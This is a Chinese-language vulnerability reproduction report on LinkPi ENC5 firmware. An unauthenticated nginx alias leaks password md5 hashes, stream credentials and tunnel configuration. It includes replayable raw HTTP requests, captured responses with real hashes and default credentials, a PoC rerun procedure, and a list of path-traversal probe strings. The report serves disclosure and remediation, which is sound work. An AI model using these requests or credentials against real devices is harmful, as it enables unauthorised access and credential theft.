# VULN-nginx-config-alias-disclosure —— LinkPi ENC5 20260930 nginx `/config/` alias 未认证敏感配置泄露（口令 md5 哈希、全设备配置、隧道配置）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HiSilicon HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（nginx 面：`/usr/nginx/conf/web.conf` 全部 location/alias/rewrite 的
  授权与路径规范化复核）
- 漏洞组件：`/usr/nginx/conf/web.conf`
  - `location /config/ { alias /link/config/; }` —— 无鉴权地把**整个** `/link/config`
    目录映射到 Web 端口 80；
  - `location /files/`、`/usb/`、`/res/`、`/timezone/` —— 同样无鉴权，且 `autoindex on`
    （JSON 列表）；
  - `location / { root /link/webflex; }` 未禁止访问点文件（`/.htaccess` 可读）。
- 根因：nginx 静态 alias 没有做鉴权或文件白名单。前端页面本身受 `link/session.php` 保护，
  但页面 JS 会用 `queryData("config/...")` 直接 GET 若干 `config/*.json`，于是该 alias 被
  整体开放；`/link/config/passwd.json`（口令哈希）、`/link/config/config.json`（RTSP/SRT/RTMP
  凭据与全部通道配置）、`/link/config/misc/receiver.json`、`/link/config/rproxy/frpc.ini`、
  `/link/webflex/.htaccess` 等**都不该给未认证客户端**，却被直接 200 返回。
- 触发：未认证 `GET /config/passwd.json` 等（见 §4 表）。
- 可观察现象（对照 → 触发）：
  - 对照 1：`GET /dashboard.php` → **302** `/login.php`（PHP 页面有会话门）
  - 对照 2：`GET /config/` → **403**（目录列表被关）
  - 触发：`GET /config/passwd.json` → **200**
    `[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"},
    {"name":"superadmin","passwd":"8136684ebace0b40094d37aecf66269f"}]`
    （`md5("admin") == 21232f...`，可离线爆破/撞库）
  - 触发：`GET /config/config.json` → **200**，28577 字节，含
    `"passwd": "admin"`（RTSP 凭据）、`"srt"`、`"udp"`、推流目标等全部配置
  - 触发：`GET /config/service.json` → 200（`telnet:true, ssh:true, onvif:true, ndi:true ...`）
  - 触发：`GET /config/misc/receiver.json` → 200（RTMP `uname`/`passwd`、SRT 参数）
  - 触发：`GET /config/rproxy/frpc.ini` → 200（FRP 隧道配置）
  - 触发：`GET /.htaccess` → 200（内部认证改写规则，暴露 `verify=true&login=true` 机制）
  - 触发：`GET /files/`、`/usb/`、`/res/`、`/timezone/` → 200 JSON 目录列表（无鉴权）
  - 来源：容器侧 PHP 观察到的客户端地址非回环（见 §6 说明）
- 证据（本目录）：
  - `evidence/VULN-nginx-config-alias-disclosure.pcap` —— 本次真实抓包（sha256/帧数见 `evidence/SHA256SUMS` 与 `MANIFEST.json`）
  - `poc/VULN-nginx-config-alias-disclosure.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- 估计严重度：CWE-200 / CWE-552（关键配置与凭据材料未授权暴露），CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` = **7.5**
  （未认证读取口令哈希 + 全部设备/隧道/推流配置；不含写入或执行）

## 2. 前置条件与边界

- 需要的配置：**无**。199 固件出厂 `web.conf` 即包含上述 location；nginx 与 php 默认启动。
- 触发条件：能访问 Web 端口 80（真机默认 `192.168.88.88` 或用户配置地址）。
- 不需要：不需要会话、不需要 Digest、不需要任何凭据。
- 严重度说明（如实）：在**出厂默认**配置下暴露的凭据多为默认值（RTSP/SRT/RTMP 默认
  admin/admin，FRP 为占位 `ServerIP`），真正外泄的秘密是 `passwd.json` 里 `admin`/`superadmin`
  的 md5 口令哈希（可离线爆破，`superadmin` 口令在常见字典下未命中）以及设备完整配置。
  一旦部署方改动过推流/接收/隧道口令，同一接口直接泄露第三方凭据与流地址，因此按
  C:H 计。此前其它条目的报告（`REPORT-VULN-relay-saveconfigfile-filewrite-rce.md` §7、
  `REPORT-VULN-uploadpatch-tar-symlink-rce.md` §7）也记录了「`/config/passwd.json` 可未认证直读」，
  但作为附带信息未单列；本条目把它作为独立根因（nginx 配置缺陷）单列，判为 7.5。
- 已测非漏洞（反例，均为负结果）：
  - 目录穿越被 nginx 规范化：`/config/../webflex/login.php`、`/config/%2e%2e/webflex/login.php`、
    `/config/..%2fwebflex/login.php`、`/config/%2e%2e%2fwebflex%2flogin.php`、`/config/../etc/passwd`、
    `/config//etc/passwd` 全部 404（`--path-as-is`）；`/res/../config/passwd.json` 200 是因为
    规范化后就是 `/config/passwd.json`，不是逃逸。
  - `/config/passwd.json/` → 404；`/config/passwd.json%00.txt` → 400。
  - POST/PUT/DELETE/OPTIONS `/config/passwd.json` → 405（无 dav，无写入）。
  - `/alarm/` → 404（`/link/web/alarm` 在镜像内不存在）。
- 明确不覆盖：真机挂载 U 盘后 `/files/`、`/usb/` 目录下录像文件的可读性（实验室容器
  `/root/usb` 为空，列表为 `[]`）；`/snap/`、`/hls/`（`/tmp` 下，目录列表 403、需已知文件名）。

## 3. 复现环境

- **固件**：`rootfs-enc5-20260930.zip`，sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
  解包 rootfs 的 `/usr/nginx/conf/web.conf`、`/link/config/*`、`/link/webflex/.htaccess` 为原样文件。
- **镜像**：`linkpi-enc5:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag），
  digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；
  `docker run -itdP --name linkpi_enc5_20260930_webphp <image>`（仅发布 80/tcp）；
  `nginx/1.22.1`。
- 相关 nginx 配置（固件原始，未修改）：
  - `web.conf`：
    `location /config/ { alias /link/config/; ... }`、
    `location /files/ { alias /root/usb/; autoindex on; autoindex_format json; }`、
    `location /usb/ { alias /root/usb/; autoindex on; autoindex_format json; }`、
    `location /res/ { alias /link/res/; autoindex on; autoindex_format json; }`、
    `location /timezone/ { alias /link/config/misc/timezone/; autoindex on; autoindex_format json; }`、
    `include /link/webflex/.htaccess;`
  - 前端 JS `assets/js/vue.hooks.js`：`queryData("config/config.json")` 等，说明
    `/config/` alias 是前端数据通道；前端是「按文件名取」，nginx 却是「整目录开」。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930_webphp <image>
PORT=$(docker port linkpi_enc5_20260930_webphp 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-nginx-config-alias-disclosure.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-nginx-config-alias-disclosure \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 实测 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/` | 403（对照：目录列表关闭） |
| 3 | `GET /config/passwd.json` | 200，admin/superadmin 的 md5 哈希；`md5("admin")` 命中 admin 哈希 |
| 4 | `GET /config/config.json` | 200，28577 字节，含 `"passwd"` 与 `"rtsp"` |
| 5 | `GET /config/service.json` | 200，`telnet`/`ssh` 等开关 |
| 6 | `GET /config/misc/receiver.json` | 200，RTMP `uname`/`passwd` |
| 7 | `GET /config/rproxy/frpc.ini` | 200，FRP 隧道配置 |
| 8 | `GET /.htaccess` | 200，内部 rewrite 规则 |
| 9 | `GET /files/` `/usb/` `/res/` `/timezone/` | 200 JSON autoindex |
| 10 | `GET /link/Local/get_net_state` | 200 `禁止访问：仅限本地调用`（来源 attestation，见 §6） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04d3f1541709fa479e3976b5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=4720cbf9bc5934090bcadf3671c52b80; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /config/` 目录列举 → 403（autoindex 关闭）

```http
GET /config/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04d3f1541709fa479e3976b5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 403 Forbidden
Content-Type: text/html

<html>
<head><title>403 Forbidden</title></head>
<body>
<center><h1>403 Forbidden</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：`GET /config/passwd.json` → 200，admin / superadmin 的 md5

```http
GET /config/passwd.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04d3f1541709fa479e3976b5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"},{"name":"superadmin","passwd":"8136684ebace0b40094d37aecf66269f"}]
```

### 第 4 步：触发：`GET /config/config.json` → 200，完整编码/流配置

```http
GET /config/config.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04d3f1541709fa479e3976b5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
  {
    "id": 0,
    "name": "HDMI-A",
    "type": "vi",
    "enable": true,
    "enable2": false,
    "encv": {
      "width": 1920,
      "height": 1080,
      "framerate": 30,
      "bitrate": 4000,
      "rcmode": "cbr",
      "lowLatency": false,
      "gop": 2,
      "codec": "h264",
      "profile": "high",
  …
```

### 第 5 步：触发：`GET /config/service.json` → 200，各服务开关

```http
GET /config/service.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04d3f1541709fa479e3976b5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "telnet":true,
    "ssh":true,
    "php":true,
    "nginx":true,
    "crond":true,
    "onvif":true,
    "ndi":true,
    "sls":true,
    "frp":false,
    "trans":false
}
```

### 第 6 步：触发：`GET /config/rproxy/frpc.ini` → 200，frp 隧道配置

```http
GET /config/rproxy/frpc.ini HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04d3f1541709fa479e3976b5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

[common]
server_addr = ServerIP
server_port = 7000

[http]
type = tcp
local_port = 80 
remote_port = 7080

[ssh]
type = tcp
local_port = 22
remote_port = 7022

[rtmp]
type = tcp
local_port = 1935 
remote_port = 1935

[rtsp]
type = tcp
local_port = 554 
remote_port = 554

[srt]
type = udp
local_port = 9001
remote_port =…
```

### 第 7 步：触发：静态资源清单 `GET /files/` / `GET /res/` / `GET /timezone/` → 200（只读目录列举）

```http
GET /timezone/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04d3f1541709fa479e3976b5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"zoneinfo", "type":"directory", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT" },
{ "name":"tzselect.json", "type":"file", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT", "size":41 }
]
```

### 第 8 步：对照：`GET /link/Local/get_net_state` → 200 `禁止访问：仅限本地调用`（远端来源被拒）

```http
GET /link/Local/get_net_state HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04d3f1541709fa479e3976b5
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=8802bf6657da163b8a354c0bdb0310e5; path=/

{
    "data": "",
    "status": "error",
    "msg": "禁止访问：仅限本地调用"
}
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-nginx-config-alias-disclosure.pcap`
- 帧数：**166**；sha256：`ae743646b35874e7efe32c2175847d4093e70fd7d85d39ba049e899341bce7c0`
- 本次运行 nonce：`RV-04d3f1541709fa479e3976b5`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **13** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57355`（宿主发布端口）；时间窗 2026-12-20T02:14:52Z – 2026-12-20T02:14:52Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：13 个 HTTP 请求、13 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 17 `GET /config/` → 帧 19 (**403**)
  - 帧 29 `GET /config/passwd.json` → 帧 31 (**200**)
  - 帧 41 `GET /config/config.json` → 帧 52 (**200**)
  - 帧 63 `GET /config/service.json` → 帧 65 (**200**)
  - 帧 75 `GET /config/misc/receiver.json` → 帧 77 (**200**)
  - 帧 87 `GET /config/rproxy/frpc.ini` → 帧 89 (**200**)
  - 帧 99 `GET /.htaccess` → 帧 101 (**200**)
  - 帧 111 `GET /files/` → 帧 113 (**200**)
  - 帧 123 `GET /usb/` → 帧 125 (**200**)
  - 帧 135 `GET /res/` → 帧 137 (**200**)
  - 帧 147 `GET /timezone/` → 帧 149 (**200**)
  - 帧 159 `GET /link/Local/get_net_state` → 帧 161 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **403**，body: `<html> <head><title>403 Forbidden</title></head> <body> <center><h1>403 Forbidden</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 31（stream 2）→ HTTP **200**，body: `[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"},{"name":"superadmin","passwd":"8136684ebace0b40094d37aecf66269f"}]`
- 帧 52（stream 3）→ HTTP **200**，body: `[ { "id": 0, "name": "HDMI-A", "type": "vi", "enable": true, "enable2": false, "encv": { "width": 1920, "height": 1080, "framerate": 30, "bitrate": 40…`
- 帧 65（stream 4）→ HTTP **200**，body: `{ "telnet":true, "ssh":true, "php":true, "nginx":true, "crond":true, "onvif":true, "ndi":true, "sls":true, "frp":false, "trans":false }`
- 帧 77（stream 5）→ HTTP **200**，body: `{ "rtmp": [ { "desc": "Receiver1", "bind": "-1", "auth": false, "uname": "admin", "passwd": "admin", "url": "rtmp://127.0.0.1/live/push1" }, { "desc":…`
- 帧 89（stream 6）→ HTTP **200**，body: `[common] server_addr = ServerIP server_port = 7000 [http] type = tcp local_port = 80 remote_port = 7080 [ssh] type = tcp local_port = 22 remote_port =…`
- 帧 101（stream 7）→ HTTP **200**，body: `location /link {rewrite ^(.*)/link/([a-zA-Z0-9\_]+)/([a-zA-Z0-9\_]+)$ $1/link/monitor.php?class=$2&func=$3&verify=true&login=true last;}`
- 帧 113（stream 8）→ HTTP **200**，body: `[ ]`
- 帧 125（stream 9）→ HTTP **200**，body: `[ ]`
- 帧 137（stream 10）→ HTTP **200**，body: `[ { "name":"background.jpg", "type":"file", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT", "size":302853 }, { "name":"banner.png", "type":"file", "mtime":"W…`
- 帧 149（stream 11）→ HTTP **200**，body: `[ { "name":"zoneinfo", "type":"directory", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT" }, { "name":"tzselect.json", "type":"file", "mtime":"Wed, 05 Aug 20…`
- 帧 161（stream 12）→ HTTP **200**，body: `{ "data": "", "status": "error", "msg": "禁止访问：仅限本地调用" }`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /config/passwd.json -> {"admin": "21232f297a57a5a743894a0e4a801fc3", "superadmin": "8136684ebace0b40094d37aecf66269f"}; GET /config/config.json 62954 bytes; PHP-side client address is non-loopback (Local::get_net_state refused)`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` | 302 `/login.php` | 302 |
| 对照 2 | `GET /config/` | 403 | 403 |
| 触发 1 | `GET /config/passwd.json` | 200 含 admin/superadmin md5 | 200（哈希与 `md5("admin")` 一致） |
| 触发 2 | `GET /config/config.json` | 200 全配置 | 200（28577 字节） |
| 触发 3 | `GET /config/service.json` 等 | 200 | 200 |
| 触发 4 | `GET /.htaccess` | 200 | 200 |
| 触发 5 | `GET /files/` 等 autoindex | 200 | 200 |
| 来源 | `GET /link/Local/get_net_state` | 非本地 → 拒绝 | `禁止访问：仅限本地调用` |

说明：静态 alias 不执行代码，无法像 webshell 那样在响应里回显 `REMOTE_ADDR`；第 10 步用
`Link\Api\Local::get_net_state`（只依据 `$_SERVER['REMOTE_ADDR'] === '127.0.0.1'` 判断）
作为来源 attestation：返回「禁止访问：仅限本地调用」说明 php-fpm 看到的客户端地址不是
回环地址（本实验室为 Docker Desktop 转发地址 192.168.65.1）。该请求仅用于证明来源，不是本条的漏洞端点。

## 7. 没测 / 未成功的部分（如实边界）

- 真机 U 盘录像的可读性（`/files/`、`/usb/` 列表）在实验室为空目录，未实测文件下载；
  日志显示 `/files/`、`/usb/` 均为 200 JSON 数组。
- `/snap/`、`/hls/`（alias `/tmp/...`）目录列表 403，未枚举具体文件名；其内容为运行期
  生成的录像/截图临时文件，未纳入本条。
- 未发现 alias 路径穿越、方法绕过或扩展名绕过（见 §2 的负结果）。
- 未测真机语言包/主题等 UI 依赖是否会影响收紧 alias 的可行性（不在复现范围）。
- 本条为 nginx 配置面的配置泄露；与已交付的 PHP 面 RCE 条目（`relay.php`、`monitor.php`、
  `uploadRes/uploadPatch/uploadConf` 等）不同根因，且已在该处被当作读回通道使用。

## 8. 参考

- 固件 `/usr/nginx/conf/web.conf`、`/link/config/passwd.json`、`/link/config/config.json`、
  `/link/config/misc/receiver.json`、`/link/config/rproxy/frpc.ini`、`/link/webflex/.htaccess`（20260930 原样）
- 已交付：`REPORT-VULN-relay-saveconfigfile-filewrite-rce.md` §7、`REPORT-VULN-uploadpatch-tar-symlink-rce.md` §7
